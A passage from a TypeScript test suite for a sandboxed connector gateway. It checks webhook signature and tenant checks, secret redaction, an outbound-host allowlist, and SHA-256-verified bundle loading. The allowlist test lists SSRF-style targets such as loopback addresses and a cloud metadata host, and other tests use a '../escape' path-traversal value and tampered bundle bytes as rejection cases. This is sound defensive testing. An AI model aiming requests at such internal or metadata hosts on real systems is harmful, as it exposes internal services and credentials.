    expect(capturedIsolateKeys).toEqual([formatWebhookIsolateKey("github", "1.4.2")]);
    expect(capturedIsolateKeys).toEqual(["github@1.4.2:webhook"]);

    const maybeConfig = Option.fromUndefinedOr(capturedConfigs[0]);
    expect(Option.isSome(maybeConfig)).toBe(true);
    if (Option.isSome(maybeConfig)) {
      const config = maybeConfig.value;
      expect(config.env).toEqual(EMPTY_ISOLATE_ENV);
      expect(Object.keys(config.env)).toEqual([]);
      expect(config.limits).toEqual({
        cpuMs: GATEWAY_WEBHOOK_DEFAULT_CPU_MS,
        subRequests: GATEWAY_WEBHOOK_SUB_REQUESTS,
      });
      expect(config.limits.subRequests).toBe(0);
      expect(config.globalOutbound).toBe(DISABLED_GLOBAL_OUTBOUND);
      expect(config.globalOutbound).toBe(EXPECTED_NULL);
      expect(JSON.stringify(config.globalOutbound)).toBe("null");
      expect(isGlobalOutboundDisabled(config.globalOutbound)).toBe(true);
    }

    // Isolate body contains ONLY the webhook fields & target webhook secret (no OAuth tokens, no DB handles).
    const maybeBody = Option.fromUndefinedOr(capturedIsolateBodies[0]);
    expect(Option.isSome(maybeBody)).toBe(true);
    if (Option.isSome(maybeBody) && Predicate.isObject(maybeBody.value)) {
      expect(Object.keys(maybeBody.value).sort()).toEqual(["connector", "deliveryId", "headers", "rawBodyBase64", "webhookSecret"]);
      expect(Predicate.hasProperty(maybeBody.value, "webhookSecret") && maybeBody.value.webhookSecret).toBe(WEBHOOK_SECRET);
    }

    expect(convexDeliveries.length).toBe(1);
    const maybeDelivery = Option.fromUndefinedOr(convexDeliveries[0]);
    expect(Option.isSome(maybeDelivery)).toBe(true);
    if (Option.isSome(maybeDelivery)) {
      expect(maybeDelivery.value.deliveryId).toBe("deliv-verified-1");
      expect(maybeDelivery.value.maybeOrganizationUuid).toEqual(Option.some(ORG_A_UUID));
      expectWireEqual(maybeDelivery.value.events, [SAMPLE_WEBHOOK_EVENT]);
    }
  });

  test("drops forged webhook payloads with HTTP 401 and 0 Convex calls while preserving zero-network isolate settings", async () => {
    const WEBHOOK_SECRET = "whsec_real_signing_secret";
    const payloadBytes = new TextEncoder().encode(JSON.stringify({ evil: true }));
    let convexCalls = 0;

    const loader: DynamicWorkerLoader = {
      get: (_isolateKey, getConfig) => ({
        getEntrypoint: () => ({
          fetch: async () => {
            const config = await getConfig();
            expect(config.limits.subRequests).toBe(0);
            expect(config.globalOutbound).toBe(EXPECTED_NULL);
            expect(Object.keys(config.env)).toEqual([]);
            return new Response(JSON.stringify({ status: "forged" }), { status: 200 });
          },
        }),
      }),
    };

    const result = await invokeSandboxedWebhookReceive({
      loader,
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-forged-1",
      headers: new Headers({ "X-Hub-Signature-256": "sha256=deadbeef" }),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () =>
        Option.some({
          connector: "github",
          maybeOrganizationUuid: Option.some(ORG_A_UUID),
          secret: WEBHOOK_SECRET,
        }),
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.none(),
      maybeCpuMs: Option.some(15),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });

    expect(result).toEqual({
      status: "forged",
      httpStatus: 401,
      error: "invalid_webhook_signature",
      forwardedCount: 0,
    });
    expect(JSON.stringify(result)).not.toContain(WEBHOOK_SECRET);
    expect(convexCalls).toBe(0);
  });

  test("refuses cross-org webhook secrets, budget exhaustion, and isolate exceptions with 0 Convex calls and zero secret leaks", async () => {
    let loaderCalls = 0;
    let convexCalls = 0;
    const payloadBytes = new TextEncoder().encode("{}");

    // 1. Cross-org webhook secret returned -> 403 refusal, 0 loader, 0 Convex calls.
    const crossOrgSecretRes = await invokeSandboxedWebhookReceive({
      loader: {
        get: () => {
          loaderCalls += 1;
          throw new Error("must not load");
        },
      },
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-cross-org",
      headers: new Headers(),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () =>
        Option.some({
          connector: "github",
          maybeOrganizationUuid: Option.some(ORG_B_UUID),
          secret: "whsec_org_b_secret",
        }),
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.none(),
      maybeCpuMs: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(crossOrgSecretRes).toEqual({
      status: "refused",
      httpStatus: 403,
      error: "webhook_tenant_mismatch",
      forwardedCount: 0,
    });
    expect(JSON.stringify(crossOrgSecretRes)).not.toContain("whsec_org_b_secret");
    expect(loaderCalls).toBe(0);
    expect(convexCalls).toBe(0);

    // 2. Exhausted webhook budget -> 429 before secret lookup, 0 loader, 0 Convex calls.
    let secretLookups = 0;
    const zeroBudget = createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 0, windowMs: 60_000 });
    const throttledRes = await invokeSandboxedWebhookReceive({
      loader: {
        get: () => {
          loaderCalls += 1;
          throw new Error("must not load");
        },
      },
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-throttled",
      headers: new Headers(),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () => {
        secretLookups += 1;
        return Option.none();
      },
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.some(zeroBudget),
      maybeCpuMs: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(throttledRes.status).toBe("budget_exceeded");
    if (throttledRes.status === "budget_exceeded") {
      expect(throttledRes.httpStatus).toBe(429);
      expect(throttledRes.forwardedCount).toBe(0);
    }
    expect(secretLookups).toBe(0);
    expect(loaderCalls).toBe(0);
    expect(convexCalls).toBe(0);

    // 3. Isolate crashes with webhook secret in error -> sanitized 502, 0 Convex calls, zero secret leak.
    const crashRes = await invokeSandboxedWebhookReceive({
      loader: {
        get: () => ({
          getEntrypoint: () => ({
            fetch: async () => {
              throw new Error("isolate OOM whsec_never_leak_this");
            },
          }),
        }),
      },
      bundle: GITHUB_BUNDLE,
      connector: "github",
      maybeOrganizationUuid: Option.some(ORG_A_UUID),
      deliveryId: "deliv-crash",
      headers: new Headers(),
      rawBody: payloadBytes,
      resolveWebhookSecret: async () =>
        Option.some({
          connector: "github",
          maybeOrganizationUuid: Option.some(ORG_A_UUID),
          secret: "whsec_never_leak_this",
        }),
      deliverVerifiedEvents: async () => {
        convexCalls += 1;
        return { ok: true };
      },
      maybeBudgetPort: Option.none(),
      maybeCpuMs: Option.none(),
      maybeMaxResponseBytes: Option.none(),
      maybeNowMs: Option.some(() => BASE_TIME_MS),
    });
    expect(crashRes).toEqual({
      status: "error",
      httpStatus: 502,
      error: "webhook_isolate_failed",
      forwardedCount: 0,
    });
    expect(JSON.stringify(crashRes)).not.toContain("whsec_never_leak_this");
    expect(convexCalls).toBe(0);
  });
});

describe("globalOutbound single-level wildcard allowlisting (#4 contract lock)", () => {
  test("matches single-level *.example.com only and rejects apex, multi-level, bare *, *.tld, IPs, localhost, and .internal", async () => {
    const seenUrls: Array<string> = [];
    const proxy = createGlobalOutboundProxy({
      allowedHosts: ["*.example.com", "*", "*.com", "*.*.example.com", "a.*.example.com", "*.localhost", "*.internal", "*.127.0.0.1"],
      maybeVerifiedConnectionHost: Option.some("*.atlassian.net"),
      upstreamFetch: async (request) => {
        seenUrls.push(request.url);
        return new Response("ok", { status: 200 });
      },
    });

    // Single-level subdomain matches *.example.com.
    const okRes = await proxy.fetch(new Request("https://api.example.com/v1/items"));
    expect(okRes.status).toBe(200);
    expect(seenUrls).toEqual(["https://api.example.com/v1/items"]);

    // Apex, multi-level, wildcard dynamic host, and unsafe wildcard targets are all rejected with 403 and 0 upstream calls.
    const rejectedCases: ReadonlyArray<{ readonly url: string; readonly expectedReason: string }> = [
      { url: "https://example.com/apex", expectedReason: "host_not_allowed" },
      { url: "https://a.b.example.com/multi-level", expectedReason: "host_not_allowed" },
      { url: "https://notexample.com/suffix-confusion", expectedReason: "host_not_allowed" },
      { url: "https://anything.com/from-bare-or-tld-wildcard", expectedReason: "host_not_allowed" },
      { url: "https://acme.atlassian.net/wildcard-dynamic-host-must-not-match", expectedReason: "host_not_allowed" },
      { url: "https://sub.localhost/loopback", expectedReason: "forbidden_host" },
      { url: "https://metadata.google.internal/cloud", expectedReason: "forbidden_host" },
      { url: "https://127.0.0.1/ip", expectedReason: "forbidden_host" },
    ];

    for (const testCase of rejectedCases) {
      const response = await proxy.fetch(new Request(testCase.url));
      expect(response.status).toBe(403);
      expectWireEqual(parseJsonUnknown(await response.text()), {
        ok: false,
        error: "outbound_host_forbidden",
        reason: testCase.expectedReason,
      });
    }

    expect(seenUrls.length).toBe(1);
    expect(isValidAllowedHostPattern("api.github.com")).toBe(true);
    expect(isValidAllowedHostPattern("*.example.com")).toBe(true);
    expect(isValidAllowedHostPattern("*")).toBe(false);
    expect(isValidAllowedHostPattern("*.com")).toBe(false);
    expect(isValidAllowedHostPattern("*.*.example.com")).toBe(false);
    expect(isValidAllowedHostPattern("a.*.example.com")).toBe(false);
    expect(isValidAllowedHostPattern("*.localhost")).toBe(false);
    expect(isValidAllowedHostPattern("*.internal")).toBe(false);
    expect(isValidAllowedHostPattern("127.0.0.1")).toBe(false);
  });
});

describe("immutable R2/D1 connector_bundles store (#4 contract lock)", () => {
  test("exports aligned CONNECTOR_BUNDLES constant, canonical R2 key helper, and D1 connector_bundles schema", () => {
    expect(GATEWAY_CONNECTOR_BUNDLES_R2_BINDING).toBe("CONNECTOR_BUNDLES");
    expect(GATEWAY_CONNECTOR_BUNDLE_MAIN_MODULE).toBe("worker.mjs");
    expect(GATEWAY_CONNECTOR_BUNDLES_D1_SCHEMA_SQL).toContain("CREATE TABLE IF NOT EXISTS connector_bundles");
    expect(GATEWAY_CONNECTOR_BUNDLES_D1_SCHEMA_SQL).toContain("PRIMARY KEY (package_name, version)");
    expect(GATEWAY_CONNECTOR_BUNDLES_D1_SCHEMA_SQL).toContain(
      "CHECK (status = 'failed' OR (r2_key IS NOT NULL AND bundle_sha256 IS NOT NULL AND manifest_json IS NOT NULL AND allowed_hosts_json IS NOT NULL))",
    );
    for (const column of [
      "package_name",
      "version",
      "connector",
      "r2_key",
      "bundle_sha256",
      "manifest_json",
      "allowed_hosts_json",
      "webhook_ingress_json",
      "status",
      "error_message",
      "created_at",
      "updated_at",
    ]) {
      expect(GATEWAY_CONNECTOR_BUNDLES_D1_SCHEMA_SQL).toContain(column);
    }

    const sampleSha = "a".repeat(64);
    const githubKey = formatConnectorBundleR2Key({
      packageName: "jive-connector-github",
      version: "1.4.2",
      bundleSha256: sampleSha,
    });
    expect(githubKey).toBe(`connectors/jive-connector-github/1.4.2/${sampleSha}/worker.mjs`);

    const jiraKey = formatConnectorBundleR2Key({
      packageName: "@jive-sh/jive-connector-jira",
      version: "2.0.0",
      bundleSha256: sampleSha,
    });
    expect(jiraKey).toBe(`connectors/@jive-sh/jive-connector-jira/2.0.0/${sampleSha}/worker.mjs`);

    expect(() => formatConnectorBundleR2Key({ packageName: "../escape", version: "1.0.0", bundleSha256: sampleSha })).toThrow();
    expect(() => formatConnectorBundleR2Key({ packageName: "jive-connector-github", version: "1.0.0", bundleSha256: "not-hex" })).toThrow();

    expect(isLoadableConnectorBundleStatus("ready")).toBe(true);
    expect(isLoadableConnectorBundleStatus("superseded")).toBe(true);
    expect(isLoadableConnectorBundleStatus("failed")).toBe(false);
  });

  test("loads ready and superseded bundles with SHA-256 verification, refuses failed bundles with 0 R2 reads, and rejects tampering", async () => {
    const workerSource = "export default { async fetch() { return new Response('ok'); } };";
    const workerBytes = new TextEncoder().encode(workerSource);
    const workerSha = await sha256Hex(workerBytes);
    const readyKey = formatConnectorBundleR2Key({
      packageName: "jive-connector-github",
      version: "1.4.2",
      bundleSha256: workerSha,
    });
    const supersededKey = formatConnectorBundleR2Key({
      packageName: "jive-connector-github",
      version: "1.4.1",
      bundleSha256: workerSha,
    });
    const failedKey = formatConnectorBundleR2Key({
      packageName: "jive-connector-github",
      version: "1.4.0",
      bundleSha256: workerSha,
    });

    const failedNullRow = {
      package_name: "jive-connector-github",
      version: "1.3.9",
      connector: "github",
      r2_key: EXPECTED_NULL,
      bundle_sha256: EXPECTED_NULL,
      manifest_json: EXPECTED_NULL,
      allowed_hosts_json: EXPECTED_NULL,
      webhook_ingress_json: EXPECTED_NULL,
      status: "failed",
      error_message: "bundle build failed before R2 upload",
      created_at: BASE_TIME_MS - 40_000,
      updated_at: BASE_TIME_MS - 35_000,
    };

    const rows = new Map<string, Readonly<Record<string, unknown>>>([
      [
        "jive-connector-github@1.4.2",
        {
          package_name: "jive-connector-github",
          version: "1.4.2",
          connector: "github",
          r2_key: readyKey,
          bundle_sha256: workerSha,
          manifest_json: JSON.stringify({
            connector: "github",
            compatibilityDate: "2027-01-01",
            compatibilityFlags: ["nodejs_compat", "streams_enable_constructors"],
            allowDynamicConnectionHost: false,
          }),
          allowed_hosts_json: JSON.stringify(["api.github.com", "*.githubusercontent.com"]),
          webhook_ingress_json: EXPECTED_NULL,
          status: "ready",
          error_message: EXPECTED_NULL,
          created_at: BASE_TIME_MS - 10_000,
          updated_at: BASE_TIME_MS,
        },
      ],
      [
        "jive-connector-github@1.4.1",
        {
          package_name: "jive-connector-github",
          version: "1.4.1",
          connector: "github",
          r2_key: supersededKey,
          bundle_sha256: workerSha,
          manifest_json: JSON.stringify({ connector: "github", allowDynamicConnectionHost: true }),
          allowed_hosts_json: JSON.stringify(["api.github.com"]),
          webhook_ingress_json: JSON.stringify({ slug: "github" }),
          status: "superseded",
          error_message: "",
          created_at: BASE_TIME_MS - 20_000,
          updated_at: BASE_TIME_MS - 15_000,
        },
      ],
      [
        "jive-connector-github@1.4.0",
        {
          package_name: "jive-connector-github",
          version: "1.4.0",
          connector: "github",
          r2_key: failedKey,
          bundle_sha256: workerSha,
          manifest_json: JSON.stringify({ connector: "github" }),
          allowed_hosts_json: JSON.stringify(["api.github.com"]),
          webhook_ingress_json: EXPECTED_NULL,
          status: "failed",
          error_message: "bundle failed readiness",
          created_at: BASE_TIME_MS - 30_000,
          updated_at: BASE_TIME_MS - 25_000,
        },
      ],
      ["jive-connector-github@1.3.9", failedNullRow],
    ]);

    const r2Objects = new Map<string, Uint8Array>([
      [readyKey, workerBytes],
      [supersededKey, workerBytes],
    ]);
    const r2GetCalls: Array<string> = [];

    const db: SqlDatabase = {
      prepare: (_query: string): SqlPreparedStatement => {
        let boundValues: ReadonlyArray<unknown> = [];
        const stmt: SqlPreparedStatement = {
          bind: (...values: Array<unknown>) => {
            boundValues = values;
            return stmt;
          },
          first: async (): Promise<unknown> => {
            const maybePkg = Option.fromUndefinedOr(boundValues[0]);
            const maybeVer = Option.fromUndefinedOr(boundValues[1]);
            if (Option.isSome(maybePkg) && Option.isSome(maybeVer) && typeof maybePkg.value === "string" && typeof maybeVer.value === "string") {
              return Option.getOrElse(Option.fromUndefinedOr(rows.get(`${maybePkg.value}@${maybeVer.value}`)), () => EXPECTED_NULL);
            }
            return EXPECTED_NULL;
          },
          all: async () => ({ results: [] }),
        };
        return stmt;
      },
    };

    const bucket: R2BundleBucket = {
      get: async (key: string): Promise<unknown> => {
        r2GetCalls.push(key);
        const maybeBytes = Option.fromUndefinedOr(r2Objects.get(key));
        if (Option.isNone(maybeBytes)) {
          return EXPECTED_NULL;
        }
        const bytes = maybeBytes.value;
        return {
          arrayBuffer: async () => {
            const copy = new Uint8Array(bytes.byteLength);
            copy.set(bytes);
            return copy.buffer;
          },
        };
      },
    };

    const store = createD1R2ConnectorBundleStore({
      db,
      bucket,
      compatibilityDate: "2026-12-01",
      compatibilityFlags: ["nodejs_compat"],
    });

    // 1. "ready" bundle loads cleanly with wildcard allowedHosts, verified SHA-256, and per-bundle compatibility overrides from manifest_json.
    const readyLoad = await store.loadIsolateBundle("jive-connector-github", "1.4.2");
    expect(readyLoad.status).toBe("ok");
    if (readyLoad.status === "ok") {
      expect(readyLoad.bundle.mainModule).toBe("worker.mjs");
      expect(readyLoad.bundle.modules).toEqual({ "worker.mjs": workerSource });
      expect(readyLoad.bundle.allowedHosts).toEqual(["api.github.com", "*.githubusercontent.com"]);
      expect(readyLoad.bundle.allowDynamicConnectionHost).toBe(false);
      expect(readyLoad.bundle.compatibilityDate).toBe("2027-01-01");
      expect(readyLoad.bundle.compatibilityFlags).toEqual(["nodejs_compat", "streams_enable_constructors"]);
      expect(readyLoad.record.maybeWebhookIngressJson).toEqual(Option.none());
      expect(readyLoad.record.maybeErrorMessage).toEqual(Option.none());

      // Verify per-bundle compatibilityDate/compatibilityFlags flow straight into env.LOADER.get config.
      const capturedLoaderConfigs: Array<DynamicWorkerConfig> = [];
      const invokeRes = await invokeSandboxedConnector({
        loader: {
          get: (_isolateKey, getConfig) => ({
            getEntrypoint: () => ({
              fetch: async () => {
                capturedLoaderConfigs.push(await getConfig());
                return new Response(SAMPLE_OK_OUTCOME_WIRE, { status: 200 });
              },
            }),
          }),
        },
        budgetPort: createInMemoryGatewayBudgetPort({ maxCallsPerWindow: 5, windowMs: 60_000 }),
        upstreamFetch: async () => new Response("{}", { status: 200 }),
        bundle: readyLoad.bundle,
        mapping: ORG_A_GITHUB_MAPPING,
        context: makeRpcContext(ORG_A_UUID, "github", Option.none()),
        args: {},
        unsealCredential: async () => ({ status: "not_found" }),
        maybeVerifiedConnectionHost: Option.none(),
        maybeLimits: Option.none(),
        maybeMaxResponseBytes: Option.none(),
        maybeNowMs: Option.some(() => BASE_TIME_MS),
      });
      expect(invokeRes.status).toBe("ok");
      const maybeCaptured = Option.fromUndefinedOr(capturedLoaderConfigs[0]);
      expect(Option.isSome(maybeCaptured)).toBe(true);
      if (Option.isSome(maybeCaptured)) {
        expect(maybeCaptured.value.compatibilityDate).toBe("2027-01-01");
        expect(maybeCaptured.value.compatibilityFlags).toEqual(["nodejs_compat", "streams_enable_constructors"]);
      }
    }

    // 2. "superseded" immutable bundle falls back to deps compatibility defaults when manifest_json omits them.
    const supersededLoad = await store.loadIsolateBundle("jive-connector-github", "1.4.1");
    expect(supersededLoad.status).toBe("ok");
    if (supersededLoad.status === "ok") {
      expect(supersededLoad.bundle.allowDynamicConnectionHost).toBe(true);
      expect(supersededLoad.bundle.compatibilityDate).toBe("2026-12-01");
      expect(supersededLoad.bundle.compatibilityFlags).toEqual(["nodejs_compat"]);
      expect(supersededLoad.record.maybeWebhookIngressJson).toEqual(Option.some(JSON.stringify({ slug: "github" })));
    }
    expect(r2GetCalls).toEqual([readyKey, supersededKey]);

    // 3. "failed" bundles (both populated and with NULL r2_key/bundle_sha256/manifest_json/allowed_hosts_json) are refused with 0 R2 reads!
    const failedLoad = await store.loadIsolateBundle("jive-connector-github", "1.4.0");
    expect(failedLoad.status).toBe("refused_failed_bundle");

    const failedNullLoad = await store.loadIsolateBundle("jive-connector-github", "1.3.9");
    expect(failedNullLoad.status).toBe("refused_failed_bundle");
    if (failedNullLoad.status === "refused_failed_bundle") {
      expect(failedNullLoad.record.maybeR2Key).toEqual(Option.none());
      expect(failedNullLoad.record.maybeBundleSha256).toEqual(Option.none());
      expect(failedNullLoad.record.maybeManifestJson).toEqual(Option.none());
      expect(failedNullLoad.record.maybeAllowedHosts).toEqual(Option.none());
      expect(failedNullLoad.record.maybeErrorMessage).toEqual(Option.some("bundle build failed before R2 upload"));
    }
    expect(r2GetCalls).toEqual([readyKey, supersededKey]);

    // 4. Tampered R2 object bytes fail closed with integrity_mismatch.
    r2Objects.set(readyKey, new TextEncoder().encode("export default { tampered: true };"));
    const tamperedLoad = await store.loadIsolateBundle("jive-connector-github", "1.4.2");
    expect(tamperedLoad.status).toBe("integrity_mismatch");

    // 5. Row with tampered r2_key or forbidden allowed_hosts_json is rejected by decodeConnectorBundleRow.
    const badKeyRow = {
      package_name: "jive-connector-github",
      version: "1.4.2",
      connector: "github",
      r2_key: "connectors/other/1.4.2/bad/worker.mjs",
      bundle_sha256: workerSha,
      manifest_json: "{}",
      allowed_hosts_json: '["api.github.com"]',
      status: "ready",
      created_at: BASE_TIME_MS,
      updated_at: BASE_TIME_MS,
    };
    expect(() => decodeConnectorBundleRow(badKeyRow)).toThrow();

    const badHostRow = {
      package_name: "jive-connector-github",
      version: "1.4.2",
      connector: "github",
      r2_key: readyKey,
      bundle_sha256: workerSha,
      manifest_json: "{}",
      allowed_hosts_json: '["*.com"]',
      status: "ready",
      created_at: BASE_TIME_MS,
      updated_at: BASE_TIME_MS,
    };
    expect(() => decodeConnectorBundleRow(badHostRow)).toThrow();
  });
});
